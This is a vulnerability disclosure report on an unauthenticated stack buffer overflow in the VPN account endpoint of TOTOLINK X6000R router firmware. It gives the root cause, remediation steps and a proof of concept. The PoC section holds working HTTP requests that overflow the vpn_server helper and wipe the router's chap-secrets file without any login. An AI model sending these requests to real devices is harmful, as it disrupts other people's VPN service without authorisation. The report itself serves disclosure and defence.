# Report 03 — Unauthenticated VPN Username Stack Buffer Overflow in vpn_server (setVpnAccountCfg) (X6000R)

| Field | Details |
|---|---|
| Vendor | TOTOLINK |
| Product | X6000R |
| Firmware | V9.4.0cu.1360_B20241207 |
| SHA-256 | `32f11a6f07b1d8e8598ae1a028d9dca58096a7d3b8e0677f5285db3672e051b6` |
| Binary | `/usr/sbin/shttpd` (endpoint `POST /cgi-bin/cstecgi.cgi`) |
| Function | `setVpnAccountCfg` (callback `0x00423c78`) → `/usr/bin/vpn_server pppuser` |
| CWE | CWE-121 / CWE-306 |
| Auth required | No |
| CVSS 3.1 | 6.5 — AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:L (MEDIUM) |
| Firmware download | https://www.totolink.net/ (X6000R download page) |

## Summary

`setVpnAccountCfg` is reachable without authentication and stores the VPN `user` value (up to 126 characters) in the `ppp_user` UCI package. The change automatically triggers `vpn_server pppuser`, which reads the username into a **16-byte** stack buffer via `Uci_Get_Str`, whose underlying `sprintf` has no size limit. A long username overwrites adjacent stack variables, including the section-name buffer; the next UCI lookup then hits a length guard that aborts the helper (`brk #0x3e8`) after it has already truncated `chap-secrets`. An unauthenticated attacker can corrupt the helper's stack and wipe the router's VPN account file.

## Root Cause

### Vulnerability — unbounded copy of the stored username into a 16-byte stack buffer

```
POST /cgi-bin/cstecgi.cgi  {"topicurl":"setVpnAccountCfg", "user":"<126 chars>", ...}   (no cookie / token)
  -> dispatcher record 0x0044ac68, auth flag = 0 -> callback 0x00423c78
  -> uci set ppp_user.<sec>.username = <126 chars>; set_lktos_effect("pppuser")
  -> lktos_reload pppuser -> vpn_server pppuser          (vpn_server 0x00400e00)
     -> Uci_Get_Str(..., username, sp+0x58 [16 bytes])  (0x00400ff4)
        -> cs_uci_get_option -> sprintf(dst, ...)        (libcscommon.so 0x12014, no size)
     -> neighbouring locals overwritten, incl. section-name buffer at sp+0xa8
     -> next UCI key > 70 bytes -> brk #0x3e8           (libcscommon.so 0x11f00)
     -> chap-secrets already truncated, not regenerated
```

- The web handler limits `user` only to its own 0x7f-byte buffer, not to the helper's 16-byte field.
- `vpn_server` passes destination buffers to `Uci_Get_Str` without any size argument.

## PoC

### Environment

- Vendor `/usr/sbin/shttpd` (AArch64) executed under QEMU user-mode/PRoot in rootless user, network and PID namespaces.
- Requests are real HTTP requests to the emulated web server, sent **without any cookie, token or prior login**.
- Loopback / synthetic LAN addresses only; no physical router or external network was contacted. Synthetic data only.

### Step 1 — Control (short username)

```http
POST /cgi-bin/cstecgi.cgi HTTP/1.1
Host: <router-ip>
Content-Type: application/json

{"topicurl":"setVpnAccountCfg","type":"2","addEffect":"1","user":"vpn8char","pass":"Synthetic-1","desc":"control","limit":"1","ip":"0.0.0.0","netmask":"0.0.0.0","accessLimit":"0"}
```

`vpn_server pppuser` exits with status 0 and the account appears in `chap-secrets`.

### Step 2 — Long username (126 characters)

```http
POST /cgi-bin/cstecgi.cgi HTTP/1.1
Host: <router-ip>
Content-Type: application/json

{"topicurl":"setVpnAccountCfg","type":"2","addEffect":"1","user":"AAAA...(126 x A)","pass":"Synthetic-2","desc":"overflow","limit":"1","ip":"0.0.0.0","netmask":"0.0.0.0","accessLimit":"0"}
```

The request returns HTTP 200 and the 126-character username is persisted.

### Verify

```
vpn_server pppuser -> SIGTRAP at libcscommon.so+0x11f00 (brk #0x3e8), exit status 133
/etc/ppp/chap-secrets -> 0 bytes (truncated, not regenerated)
web server keeps running
```

### Oracle scripts

| File | Purpose |
|---|---|
| `runs/run_vpn_reload_shared_tmp_e2e_2.sh` | End-to-end run: HTTP request → apply daemon → `vpn_server pppuser` |

## Impact

- Unauthenticated stack memory corruption in the VPN account helper.
- Integrity/availability impact on VPN: the generated `chap-secrets` file is wiped, breaking existing VPN accounts until the configuration is repaired.

**Preconditions:** network access to the web management interface; no credentials.

## Validation

| Item | Status |
|---|---|
| Environment | QEMU user-mode / PRoot, isolated namespaces (exact vendor web server) |
| Reproduction level | HTTP request to the vendor web server, automatic helper execution (end-to-end within the emulator) |
| Authentication used | None (no cookie / token) |
| Network isolation | Loopback-only / private namespace |
| Controls | 8-character username completes normally |
| Data | Synthetic only |
| Physical device tested | No |
| Evidence artifacts | `runs/run_vpn_reload_shared_tmp_e2e_2.sh` |

## Limitations

- With the 126-character limit imposed by the web handler, the overflow does not reach the helper's saved return address or stack canary; code execution is not possible through this path. The demonstrated impact is helper termination and loss of the VPN account file.
- Effects on a live VPN service and behaviour on a physical device were not verified.

## Remediation

1. Require an authenticated session for `setVpnAccountCfg` (and the other VPN account topics).
2. Pass the destination size to `Uci_Get_Str`/`cs_uci_get_option` and use `snprintf`.
3. Enforce the username/password/description length limits on the server side.

## Credit

- Please credit: doanmanhducz (Dokja Doan)
